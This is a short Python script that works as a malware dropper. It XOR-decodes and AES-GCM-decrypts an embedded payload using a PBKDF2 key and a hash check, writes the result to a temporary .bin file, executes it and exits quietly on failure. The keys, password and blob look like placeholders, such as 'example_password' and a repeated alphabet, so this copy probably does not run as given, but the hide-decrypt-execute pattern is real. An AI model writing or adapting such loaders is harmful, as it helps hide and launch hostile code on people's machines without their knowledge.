import base64
import hashlib
import os
import subprocess
import sys
import tempfile
_n = base64.b64decode('AAECAwQFBgcICQoL')
_t = base64.b64decode('AAECAwQFBgcICQoLDA0ODw==')
_k = base64.b64decode('EBESExQVFhcYGRobHB0eHw==')
_s = base64.b64decode('ICEiIyQlJicoKSorLC0uLw==')
_h = base64.b64decode('MDEyMzQ1Njc4OTo7PD0+P0BBQkNERUZHSElKS0xNTk8=')
_p = base64.b64decode('ZXhhbXBsZV9wYXNzd29yZA==')
_blob = 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo='
def _derive(password, salt):
    return hashlib.pbkdf2_hmac('sha256', password, salt, 100000, dklen=32)
def _unxor(data, key):
    return bytes(b ^ key[i % len(key)] for (i, b) in enumerate(data))
def _load():
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    raw = _unxor(base64.b64decode(_blob), _k)
    plain = AESGCM(_derive(_p, _s)).decrypt(_n, raw + _t, None)
    if hashlib.sha256(plain).digest() != _h:
        raise ValueError('integrity')
    return plain
def main():
    try:
        payload = _load()
        fd, path = tempfile.mkstemp(suffix='.bin')
        with os.fdopen(fd, 'wb') as handle:
            handle.write(payload)
        subprocess.Popen([path], close_fds=True)
    except Exception:
        sys.exit(1)
        return None
if __name__ == '__main__':
    main()
